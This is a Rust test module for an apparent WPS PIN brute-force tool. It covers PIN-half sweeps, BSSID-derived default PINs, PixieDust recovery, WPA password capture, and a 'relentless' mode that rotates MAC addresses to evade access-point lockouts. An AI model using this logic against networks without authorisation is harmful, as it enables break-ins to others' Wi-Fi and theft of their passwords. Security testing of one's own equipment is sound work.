        let helper = gate.spawn_stop(Arc::clone(&stop));
        let bundle = pixie_bundle(&expected_pin, &zero, &zero);
        let started = Instant::now();
        let result = campaign.run_pixie(&bundle, &cx);
        let elapsed = started.elapsed();
        gate.release();
        helper.join().expect("stop helper");
        assert!(!result.found);
        assert!(campaign.pixie_worker.is_none());
        assert!(elapsed < Duration::from_secs(2), "stop waited on the search");
    }

    #[test]
    fn stopped_search_does_not_claim_there_were_no_matches() {
        let dir = temp_dir("pixie-stopped-log");
        let zero = [0u8; SECRET_NONCE_LEN];
        let gate = Gate::new();
        let expected_pin = pixie_pin();
        let mut campaign = campaign_for(target_default(), &dir)
            .with_recover_pin(gate.recover())
            .with_pixie_poll(Duration::from_millis(1));
        let (mut cx, logs, stop) = context();
        let helper = gate.spawn_stop(Arc::clone(&stop));
        let out = AttemptOutcome {
            result: PinResult::FirstHalfWrong,
            pin: expected_pin.clone(),
            pixie: Some(pixie_bundle(&expected_pin, &zero, &zero)),
            ..AttemptOutcome::default()
        };
        let found = campaign.try_pixie(&expected_pin, &out, &mut cx);
        gate.release();
        helper.join().expect("stop helper");
        assert!(!found);
        let lines = logs_of(&logs);
        assert!(!lines.iter().any(|line| line.contains("no PixieDust matches")));
    }

    #[test]
    fn halt_pixie_drops_the_worker_handle_without_joining() {
        let dir = temp_dir("pixie-halt");
        let gate = Gate::new();
        let mut campaign = campaign_for(target_default(), &dir);
        campaign.pixie_worker = Some(parked_worker(&gate));
        let started = Instant::now();
        campaign.halt_pixie();
        assert!(campaign.pixie_worker.is_none());
        assert!(started.elapsed() < Duration::from_secs(2));
        gate.release();
    }

    #[test]
    fn teardown_halts_the_pixie_worker_and_is_idempotent() {
        let dir = temp_dir("pixie-teardown");
        let gate = Gate::new();
        let mut campaign = campaign_for(target_default(), &dir);
        campaign.pixie_worker = Some(parked_worker(&gate));
        campaign.teardown_inner();
        assert!(campaign.pixie_worker.is_none());
        campaign.teardown_inner();
        assert!(campaign.pixie_worker.is_none());
        gate.release();
    }

    // ----- resume verification ---------------------------------------------------

    #[test]
    fn resume_verifies_pin_psk_unchanged() {
        let dir = temp_dir("resume-unchanged");
        let known = full_pin("1357", "246");
        write_done_state(&dir, &known, "originalpsk", BSSID);
        let tried: Arc<Mutex<Vec<String>>> = Arc::default();
        let mut campaign = campaign_for(target_default(), &dir)
            .with_known_pins(|_| Vec::new())
            .with_try(scripted_try(&known, "originalpsk", Arc::clone(&tried)));
        let _logs = run_loop_logged(&mut campaign);
        assert_eq!(campaign.state.phase, "done");
        assert_eq!(campaign.state.found_pin.as_deref(), Some(known.as_str()));
        assert_eq!(campaign.state.found_psk.as_deref(), Some("originalpsk"));
        let tried = tried.lock().unwrap();
        assert_eq!(tried.len(), 1);
        assert_eq!(tried[0], known);
    }

    #[test]
    fn resume_catches_psk_rotation() {
        let dir = temp_dir("resume-rotated");
        let known = full_pin("1357", "246");
        write_done_state(&dir, &known, "oldpassword", BSSID);
        let tried: Arc<Mutex<Vec<String>>> = Arc::default();
        let mut campaign = campaign_for(target_default(), &dir)
            .with_known_pins(|_| Vec::new())
            .with_try(scripted_try(&known, "rotatedpassword", tried));
        run_loop(&mut campaign);
        assert_eq!(campaign.state.phase, "done");
        assert_eq!(campaign.state.found_pin.as_deref(), Some(known.as_str()));
        assert_eq!(campaign.state.found_psk.as_deref(), Some("rotatedpassword"));
    }

    #[test]
    fn resume_pin_changed_resets_sweep() {
        let dir = temp_dir("resume-changed");
        let stored = full_pin("1357", "246");
        write_done_state(&dir, &stored, "oldpassword", BSSID);
        let mut campaign = campaign_for(target_default(), &dir);
        assert_eq!(campaign.state.found_pin.as_deref(), Some(stored.as_str()));
        campaign.state.phase = "verify".to_string();
        let (mut cx, _logs, _stop) = context();
        let out = AttemptOutcome {
            result: PinResult::FirstHalfWrong,
            pin: stored.clone(),
            ..AttemptOutcome::default()
        };
        campaign.apply_outcome(&stored, &out, &mut cx);
        assert!(campaign.state.found_pin.is_none());
        assert!(campaign.state.found_psk.is_none());
        assert!(campaign.state.first_half.is_none());
        assert_eq!(campaign.state.phase, "common");
        assert_eq!(campaign.state.common_index, 0);
    }

    #[test]
    fn resume_state_without_bssid_uses_the_campaign_bssid() {
        let dir = temp_dir("resume-no-bssid");
        let path = state_path(&dir, BSSID);
        std::fs::write(&path, r#"{"phase":"done","found_pin":"12345670","found_psk":"pw"}"#)
            .unwrap();
        assert!(load_run_state(&dir, BSSID).is_none());
        let campaign = campaign_for(target_default(), &dir);
        assert_eq!(campaign.state.bssid, BSSID);
        assert_eq!(campaign.state.found_pin.as_deref(), Some("12345670"));
        assert!(campaign.pending_logs.iter().any(|line| line.contains("resumed campaign")));
    }

    #[test]
    fn second_half_sweep_skips_already_tested_dummy() {
        let dir = temp_dir("skip-dummy");
        let known = full_pin("1357", "246");
        let tried: Arc<Mutex<Vec<String>>> = Arc::default();
        let mut campaign = campaign_for(target_default(), &dir).with_try(scripted_try(
            &known,
            "pw",
            Arc::clone(&tried),
        ));
        run_loop(&mut campaign);
        let dummy = full_pin("1357", "000");
        let tried = tried.lock().unwrap();
        assert_eq!(tried.iter().filter(|pin| **pin == dummy).count(), 1);
    }

    #[test]
    fn first_half_confirmed_switches_phase() {
        let dir = temp_dir("first-half-phase");
        let known = full_pin("2468", "135");
        let tried: Arc<Mutex<Vec<String>>> = Arc::default();
        let mut campaign =
            campaign_for(target_default(), &dir).with_try(scripted_try(&known, "x", tried));
        run_loop(&mut campaign);
        assert_eq!(campaign.state.found_pin.as_deref(), Some(known.as_str()));
        assert_eq!(campaign.state.first_half.as_deref(), Some("2468"));
    }

    #[test]
    fn run_state_persisted_and_resumed() {
        let dir = temp_dir("persist-resume");
        let known = full_pin("1357", "246");
        let tried: Arc<Mutex<Vec<String>>> = Arc::default();
        let mut campaign =
            campaign_for(target_default(), &dir).with_try(scripted_try(&known, "pw", tried));
        run_loop(&mut campaign);
        let path = state_path(&dir, BSSID);
        assert!(path.exists());
        let text = std::fs::read_to_string(&path).expect("state file");
        let data: serde_json::Value = serde_json::from_str(&text).expect("state json");
        assert_eq!(data["found_pin"], serde_json::json!(known));
        assert_eq!(data["phase"], serde_json::json!("done"));
        let resumed = campaign_for(target_default(), &dir);
        assert_eq!(resumed.state.found_pin.as_deref(), Some(known.as_str()));
    }

    #[test]
    fn rate_limit_does_not_skip_untested_pin() {
        let dir = temp_dir("rate-limit");
        let known = full_pin("1357", "246");
        let tried: Arc<Mutex<Vec<String>>> = Arc::default();
        let tried_for_try = Arc::clone(&tried);
        let known_for_try = known.clone();
        let mut proto_left = 2usize;
        let mut campaign = campaign_for(target_default(), &dir)
            .with_known_pins(|_| Vec::new())
            .with_try(move |_state, _cycle, pin| {
                tried_for_try.lock().unwrap().push(pin.to_string());
                if proto_left > 0 {
                    proto_left -= 1;
                    return AttemptOutcome {
                        result: PinResult::ProtoError,
                        pin: pin.to_string(),
                        detail: "rate-limit".to_string(),
                        ..AttemptOutcome::default()
                    };
                }
                scripted_outcome(&known_for_try, "pw", pin)
            });
        run_loop(&mut campaign);
        {
            let tried = tried.lock().unwrap();
            assert_eq!(tried[0], COMMON_PINS[0]);
            assert_eq!(tried[1], COMMON_PINS[0]);
            assert_eq!(tried[2], COMMON_PINS[0]);
        }
        assert_eq!(campaign.state.found_pin.as_deref(), Some(known.as_str()));
        assert!(campaign.state.tested < campaign.state.attempts);
    }

    #[test]
    fn teardown_releases_lease_and_saves_state() {
        let dir = temp_dir("teardown-lease");
        let ap = target_default();
        let array = FakeArray::new(ap.clone());
        let released = Arc::clone(&array.released);
        let mut campaign = WpsCampaign::new(Box::new(array), ap, dummy_association_builder())
            .with_state_dir(dir.clone());
        let lease = campaign
            .array
            .lease(LeaseSpec {
                channel: campaign.channel,
                bssid: Bssid::parse(&campaign.bssid).ok(),
                enable_rx_acks: campaign.tx_ack,
                active_monitor: true,
            })
            .expect("lease");
        campaign.lease = Some(lease);
        campaign.state.tested = 42;
        campaign.teardown().expect("teardown");
        assert!(released.load(Ordering::SeqCst));
        assert!(campaign.lease.is_none());
        assert!(state_path(&dir, BSSID).exists());
        let saved = load_run_state(&dir, BSSID).expect("saved state");
        assert_eq!(saved.tested, 42);
    }

    // ----- .run progress surfacing ----------------------------------------------

    #[test]
    fn load_run_state_roundtrip_and_missing() {
        let dir = temp_dir("load-state");
        assert!(load_run_state(&dir, BSSID).is_none());
        write_done_state(&dir, "12345670", "pw", BSSID);
        let state = load_run_state(&dir, BSSID).expect("state");
        assert_eq!(state.found_pin.as_deref(), Some("12345670"));
        assert_eq!(state.phase, "done");
        std::fs::write(state_path(&dir, BSSID), "{not json").unwrap();
        assert!(load_run_state(&dir, BSSID).is_none());
    }

    #[test]
    fn run_progress_line_cracked_is_silent() {
        let state = CampaignState {
            bssid: "x".to_string(),
            phase: "done".to_string(),
            found_pin: Some("12345670".to_string()),
            ..CampaignState::default()
        };
        assert!(run_progress_line(&state).is_none());
    }

    #[test]
    fn run_progress_line_first_half_uses_11k() {
        let state = CampaignState {
            bssid: "x".to_string(),
            phase: "first_half".to_string(),
            tested: 3200,
            ..CampaignState::default()
        };
        let line = run_progress_line(&state).expect("progress line");
        assert!(line.contains("3,200"));
        assert!(line.contains("11k"));
    }

    #[test]
    fn run_progress_line_second_half_uses_1k() {
        let state = CampaignState {
            bssid: "x".to_string(),
            phase: "second_half".to_string(),
            first_half: Some("1357".to_string()),
            p2_index: 970,
            ..CampaignState::default()
        };
        let line = run_progress_line(&state).expect("progress line");
        assert!(line.contains("970"));
        assert!(line.contains("1k"));
        assert!(line.contains("1357"));
    }

    #[test]
    fn run_progress_line_exhausted() {
        let state = CampaignState {
            bssid: "x".to_string(),
            phase: "failed".to_string(),
            tested: 11000,
            ..CampaignState::default()
        };
        let line = run_progress_line(&state).expect("progress line");
        assert!(line.contains("exhausted"));
    }

    #[test]
    fn eta_and_compact_count_formatting() {
        assert_eq!(fmt_eta(None), "?");
        assert_eq!(fmt_eta(Some(12.9)), "12s");
        assert_eq!(fmt_eta(Some(125.0)), "2m");
        assert_eq!(fmt_eta(Some(5400.0)), "1.5h");
        assert_eq!(compact_count(999), "999");
        assert_eq!(compact_count(1500), "1.5k");
        assert_eq!(compact_count(15_000), "15k");
    }

    // ----- dead-first-half skip (no re-trying a ruled-out prefix) -----------------

    #[test]
    fn dead_first_half_skips_shared_prefix_common() {
        let dir = temp_dir("dead-prefix-common");
        let mut campaign = campaign_for(target_default(), &dir).with_known_pins(|_| Vec::new());
        assert!(COMMON_PINS.contains(&"12345670"));
        assert!(COMMON_PINS.contains(&"12345678"));
        let (mut cx, _logs, _stop) = context();
        let mut seen: Vec<String> = Vec::new();
        for _ in 0..(COMMON_PINS.len() + 5) {
            let Some(pin) = campaign.next_pin() else {
                break;
            };
            if campaign.state.phase != "common" {
                break;
            }
            seen.push(pin.clone());
            let out = AttemptOutcome {
                result: PinResult::FirstHalfWrong,
                pin: pin.clone(),
                ..AttemptOutcome::default()
            };
            campaign.apply_outcome(&pin, &out, &mut cx);
        }
        assert_eq!(seen[0], "12345670");
        assert!(campaign.state.dead_first_halves.iter().any(|half| half == "1234"));
        assert!(!seen.iter().any(|pin| pin == "12345678"));
    }

    #[test]
    fn changed_pin_forgets_the_old_pins_dead_first_halves() {
        let dir = temp_dir("changed-pin-halves");
        let mut campaign = campaign_for(target_default(), &dir)
            .with_known_pins(|_| vec!["00025614".to_string(), "20001322".to_string()]);
        campaign.state.dead_first_halves = vec!["0002".to_string(), "2000".to_string()];
        campaign.state.found_pin = Some("12345670".to_string());
        campaign.state.phase = "verify".to_string();
        let (mut cx, _logs, _stop) = context();
        let out = AttemptOutcome {
            result: PinResult::FirstHalfWrong,
            pin: "12345670".to_string(),
            ..AttemptOutcome::default()
        };
        campaign.apply_verify_outcome("12345670", &out, &mut cx);
        assert_eq!(campaign.state.dead_first_halves, vec!["1234".to_string()]);
        assert_eq!(campaign.next_pin().as_deref(), Some("00025614"));
    }

    #[test]
    fn dead_first_half_skips_common_prefix_in_sweep() {
        let dir = temp_dir("dead-prefix-sweep");
        let mut campaign = campaign_for(target_default(), &dir);
        campaign.state.phase = "first_half".to_string();
        campaign.state.dead_first_halves = vec!["0000".to_string()];
        campaign.state.p1_index = 0;
        let pin = campaign.next_pin().expect("next pin");
        assert_eq!(pin, full_pin("0001", "000"));
        assert_eq!(campaign.state.p1_index, 1);
    }

    // ----- BSSID-derived default PINs (known_pins) --------------------------------

    #[test]
    fn known_pins_for_generates_valid_candidates() {
        let a = known_pins_for("00:11:22:33:44:55");
        let b = known_pins_for("001122334455");
        assert!(!a.is_empty());
        assert_eq!(a, b);
        assert!(
            a.iter().all(|pin| pin.len() == 8 && pin.bytes().all(|byte| byte.is_ascii_digit()))
        );
        let mut deduped = a.clone();
        deduped.sort();
        deduped.dedup();
        assert_eq!(deduped.len(), a.len());
        assert!(known_pins_for("00:11:22").is_empty());
    }

    #[test]
    fn campaign_seeds_oui_pins_ahead_of_common() {
        let dir = temp_dir("oui-pins");
        let bssid = "00:18:e7:aa:bb:cc";
        let oui_pins = known_pins_for(bssid);
        assert!(!oui_pins.is_empty());
        let campaign = campaign_for(target(bssid, "Net", 1), &dir);
        assert_eq!(campaign.oui_pin_count, oui_pins.len());
        assert_eq!(&campaign.common_pins[..oui_pins.len()], oui_pins.as_slice());
        assert!(campaign.common_pins.iter().any(|pin| pin == COMMON_PINS[0]));
        let mut deduped = campaign.common_pins.clone();
        deduped.sort();
        deduped.dedup();
        assert_eq!(deduped.len(), campaign.common_pins.len());
    }

    #[test]
    fn campaign_seeds_generated_pins_for_any_bssid() {
        let dir = temp_dir("generated-pins");
        let bssid = "fe:dc:ba:98:76:54";
        let campaign = campaign_for(target(bssid, "Net", 1), &dir);
        assert!(campaign.oui_pin_count > 0);
        let oui_pins = known_pins_for(bssid);
        assert_eq!(&campaign.common_pins[..campaign.oui_pin_count], oui_pins.as_slice());
        assert!(
            COMMON_PINS
                .iter()
                .all(|pin| campaign.common_pins.iter().any(|candidate| candidate == pin))
        );
    }

    // ----- lost-reply retry (timeout-as-NACK on a known-NACKing AP) ----------------

    #[test]
    fn lost_reply_retries_for_nacking_ap() {
        let dir = temp_dir("nacking");
        let mut campaign = campaign_for(target_default(), &dir);
        let (mut cx, _logs, _stop) = context();
        let nack = AttemptOutcome {
            result: PinResult::FirstHalfWrong,
            pin: "00000000".to_string(),
            config_error: Some(18),
            ..AttemptOutcome::default()
        };
        assert!(!campaign.should_retry_lost_reply("00000000", &nack, &mut cx));
        assert!(campaign.ap_sends_nacks);
        let silent = AttemptOutcome {
            result: PinResult::FirstHalfWrong,
            pin: "01030006".to_string(),
            via_timeout: true,
            ..AttemptOutcome::default()
        };
        assert!(campaign.should_retry_lost_reply("01030006", &silent, &mut cx));
    }

    #[test]
    fn lost_reply_no_retry_for_silent_ap() {
        let dir = temp_dir("silent-ap");
        let mut campaign = campaign_for(target_default(), &dir);
        let (mut cx, _logs, _stop) = context();
        let out = AttemptOutcome {
            result: PinResult::FirstHalfWrong,
            pin: "01030006".to_string(),
            via_timeout: true,
            ..AttemptOutcome::default()
        };
        assert!(!campaign.should_retry_lost_reply("01030006", &out, &mut cx));
    }

    #[test]
    fn lost_reply_retry_is_bounded() {
        let dir = temp_dir("retry-bounded");
        let mut campaign = campaign_for(target_default(), &dir);
        campaign.ap_sends_nacks = true;
        let (mut cx, _logs, _stop) = context();
        let out = AttemptOutcome {
            result: PinResult::FirstHalfWrong,
            pin: "01030006".to_string(),
            via_timeout: true,
            ..AttemptOutcome::default()
        };
        let mut trues = 0usize;
        for _ in 0..50 {
            if campaign.should_retry_lost_reply("01030006", &out, &mut cx) {
                trues += 1;
            } else {
                break;
            }
        }
        assert_eq!(trues, MAX_TIMEOUT_RETRIES);
    }

    // ----- refusal / lock handling -----------------------------------------------

    #[test]
    fn active_refusal_bails_not_churns() {
        let dir = temp_dir("refusal-bail");
        let mut campaign =
            campaign_for(target_default(), &dir).with_try(|_state, _cycle, pin| AttemptOutcome {
                result: PinResult::Timeout,
                pin: pin.to_string(),
                refused: true,
                detail: "AP disassociated us (802.1X-auth-failed)".to_string(),
                ..AttemptOutcome::default()
            });
        run_loop(&mut campaign);
        assert_eq!(campaign.status(), "failed");
        assert_eq!(campaign.state.tested, 0);
        assert_eq!(campaign.state.attempts, REFUSAL_BAIL);
    }

    #[test]
    fn permanent_wps_lock_bails_after_zero_progress_cycles() {
        let dir = temp_dir("permanent-lock");
        let mut ap = target_default();
        ap.wps_locked = true;
        let mut campaign =
            campaign_for(ap, &dir).with_handle_lock(|lock, _beacon_locked, _wait| lock.end_lock());
        run_loop(&mut campaign);
        assert_eq!(campaign.status(), "failed");
        assert_eq!(campaign.state.tested, 0);
        assert_eq!(campaign.consecutive_locks_no_progress, MAX_LOCKS_NO_PROGRESS);
        assert_eq!(
            campaign.fail_reason(),
            Some("WPS stayed locked for 5 cycles without PIN progress")
        );
    }

    #[test]
    fn relentless_never_bails_on_refusals() {
        let dir = temp_dir("relentless-refusals");
        let stop = Arc::new(TestAtomicBool::new(false));
        let hits = Arc::new(AtomicUsize::new(0));
        let rotations = Arc::new(AtomicUsize::new(0));
        let hits_for_try = Arc::clone(&hits);
        let stop_for_try = Arc::clone(&stop);
        let rotations_for_mac = Arc::clone(&rotations);
        let mut campaign = campaign_for(target_default(), &dir)
            .with_wps_input(WpsInput { relentless: true, ..WpsInput::default() })
            .with_relentless_pause(Duration::ZERO)
            .with_mac_generator(move || {
                rotations_for_mac.fetch_add(1, Ordering::SeqCst);
                ARMED_MAC
            })
            .with_try(move |_state, _cycle, pin| {
                let count = hits_for_try.fetch_add(1, Ordering::SeqCst) + 1;
                if count >= 7 {
                    stop_for_try.store(true, Ordering::SeqCst);
                }
                AttemptOutcome {
                    result: PinResult::Timeout,
                    pin: pin.to_string(),
                    refused: true,
                    detail: "AP disassociated us (802.1X-auth-failed)".to_string(),
                    ..AttemptOutcome::default()
                }
            });
        let _logs = run_loop_with_stop(&mut campaign, &stop);
        assert_ne!(campaign.status(), "failed");
        assert!(hits.load(Ordering::SeqCst) > REFUSAL_BAIL);
        assert!(rotations.load(Ordering::SeqCst) >= 1);
    }

    #[test]
    fn relentless_does_not_bail_on_permanent_lock() {
        let dir = temp_dir("relentless-lock");
        let stop = Arc::new(TestAtomicBool::new(false));
        let calls = Arc::new(AtomicUsize::new(0));
        let stop_for_lock = Arc::clone(&stop);
        let calls_for_lock = Arc::clone(&calls);
        let mut ap = target_default();
        ap.wps_locked = true;
        let mut campaign = campaign_for(ap, &dir)
            .with_wps_input(WpsInput { relentless: true, ..WpsInput::default() })
            .with_relentless_pause(Duration::ZERO)
            .with_handle_lock(move |lock, _beacon_locked, _wait| {
                lock.end_lock();
                let count = calls_for_lock.fetch_add(1, Ordering::SeqCst) + 1;
                if count >= 8 {
                    stop_for_lock.store(true, Ordering::SeqCst);
                }
            });
        let _logs = run_loop_with_stop(&mut campaign, &stop);
        assert_ne!(campaign.status(), "failed");
        assert!(calls.load(Ordering::SeqCst) > MAX_LOCKS_NO_PROGRESS);
    }

    #[test]
    fn relentless_wraps_exhausted_keyspace() {
        let dir = temp_dir("relentless-wrap");
        let stop = Arc::new(TestAtomicBool::new(false));
        let stop_for_try = Arc::clone(&stop);
        let mut campaign = campaign_for(target_default(), &dir)
            .with_known_pins(|_| Vec::new())
            .with_wps_input(WpsInput { relentless: true, ..WpsInput::default() })
            .with_relentless_pause(Duration::ZERO)
            .with_try(move |state, cycle, pin| {
                if state.phase == "common" && cycle >= 1 {
                    stop_for_try.store(true, Ordering::SeqCst);
                }
                AttemptOutcome {
                    result: PinResult::FirstHalfWrong,
                    pin: pin.to_string(),
                    ..AttemptOutcome::default()
                }
            });
        campaign.state.phase = "first_half".to_string();
        campaign.state.p1_index = 9999;
        let _logs = run_loop_with_stop(&mut campaign, &stop);
        assert!(campaign.sweep_cycle >= 1);
        assert_ne!(campaign.status(), "failed");
    }

    #[test]
    fn wps_input_defaults() {
        let w = WpsInput::default();
        assert!(!w.relentless);
        assert_eq!(w.attempt_delay, 0.0);
        assert_eq!(w.max_lock_wait, 360.0);
    }

    #[test]
    fn lock_counter_resets_after_pin_progress() {
        let dir = temp_dir("lock-reset");
        let mut campaign = campaign_for(target_default(), &dir);
        campaign.consecutive_locks_no_progress = 4;
        let (mut cx, _logs, _stop) = context();
        let out = AttemptOutcome {
            result: PinResult::FirstHalfWrong,
            pin: "12345670".to_string(),
            ..AttemptOutcome::default()
        };
        campaign.apply_outcome("12345670", &out, &mut cx);
        assert_eq!(campaign.consecutive_locks_no_progress, 0);
    }

    #[test]
    fn silence_does_not_bail() {
        let dir = temp_dir("silence");
        let stop = Arc::new(TestAtomicBool::new(false));
        let hits = Arc::new(AtomicUsize::new(0));
        let hits_for_try = Arc::clone(&hits);
        let stop_for_try = Arc::clone(&stop);
        let mut campaign =
            campaign_for(target_default(), &dir).with_try(move |_state, _cycle, pin| {
                let count = hits_for_try.fetch_add(1, Ordering::SeqCst) + 1;
                if count >= 5 {
                    stop_for_try.store(true, Ordering::SeqCst);
                }
                AttemptOutcome {
                    result: PinResult::Timeout,
                    pin: pin.to_string(),
                    detail: "AP didn't respond".to_string(),
                    ..AttemptOutcome::default()
                }
            });
        let _logs = run_loop_with_stop(&mut campaign, &stop);
        assert!(hits.load(Ordering::SeqCst) >= 5);
        assert_ne!(campaign.status(), "failed");
    }

    #[test]
    fn config_error_setup_locked_locks_immediately() {
        let dir = temp_dir("setup-locked");
        let mut campaign = campaign_for(target_default(), &dir);
        let before = campaign.state.common_index;
        let (mut cx, _logs, _stop) = context();
        let out = AttemptOutcome {
            result: PinResult::ProtoError,
            pin: "12345670".to_string(),
            config_error: Some(15),
            ..AttemptOutcome::default()
        };
        campaign.apply_outcome("12345670", &out, &mut cx);
        assert!(campaign.lock.is_locked(false));
        assert_eq!(campaign.state.common_index, before);
    }

    #[test]
    fn handle_lock_hard_breaks_when_the_beacon_lock_clears() {
        let dir = temp_dir("hard-lock-break");
        let calls = Arc::new(AtomicUsize::new(0));
        let calls_for_beacon = Arc::clone(&calls);
        let mut campaign = campaign_for(target_default(), &dir).with_beacon_locked(move || {
            calls_for_beacon.fetch_add(1, Ordering::SeqCst);
            false
        });
        let (mut cx, _logs, _stop) = context();
        campaign.handle_lock(&mut cx, true, true);
        assert!(campaign.lock.has_observed());
        assert!(campaign.lock.observed_durations()[0] < 5.0);
        assert_eq!(campaign.lock.strikes, 0);
        assert!(campaign.lock_kind.is_none());
        assert!(calls.load(Ordering::SeqCst) >= 1);
    }

    #[test]
    fn first_soft_lock_waits_only_the_probe_window() {
        let dir = temp_dir("soft-probe");
        let mut campaign = campaign_for(target_default(), &dir)
            .with_tx_ack(false)
            .with_soft_probe(Duration::from_millis(50));
        let (mut cx, _logs, _stop) = context();
        for _ in 0..campaign.lock.strike_threshold {
            campaign.lock.note_reject_before_pin_answer();
        }
        assert!(campaign.lock.is_locked(false));
        campaign.handle_lock(&mut cx, false, true);
        assert!(campaign.lock.observed_durations()[0] < 1.0);
        assert_eq!(campaign.lock.strikes, 0);
    }

    #[test]
    fn lock_tracker_has_observed_flag() {
        let mut lock = LockTracker::new(30.0, 360.0, 60.0);
        assert!(!lock.has_observed());
        lock.begin_lock();
        lock.end_lock();
        assert!(lock.has_observed());
    }

    // ----- Focus metadata / eligibility -------------------------------------------

    #[test]
    fn campaign_metadata_and_eligibility() {
        let dir = temp_dir("metadata");
        let mut ap = target_default();
        ap.wps = true;
        ap.encryption = "WPA2".to_string();
        assert!(WpsCampaign::visible(&ap));
        assert!(WpsCampaign::ineligible_reason(&ap).is_none());
        let campaign = campaign_for(ap.clone(), &dir);
        assert_eq!(campaign.key(), "wps");
        assert_eq!(campaign.button_id(), Some("btn-wps-pin"));
        assert_eq!(campaign.idle_label(), "WPS PIN");
        assert_eq!(campaign.run_label(), "Stop PIN");
        assert_eq!(campaign.channel(), Some(Channel::new(1)));
        let mut locked = ap.clone();
        locked.wps_locked = true;
        assert_eq!(WpsCampaign::ineligible_reason(&locked).as_deref(), Some("WPS locked"));
        let mut hidden = ap.clone();
        hidden.ssid_bytes = None;
        assert_eq!(
            WpsCampaign::ineligible_reason(&hidden).as_deref(),
            Some("hidden SSID: can't associate")
        );
        let mut wep = ap;
        wep.encryption = "WEP".to_string();
        assert!(!WpsCampaign::visible(&wep));
    }
}
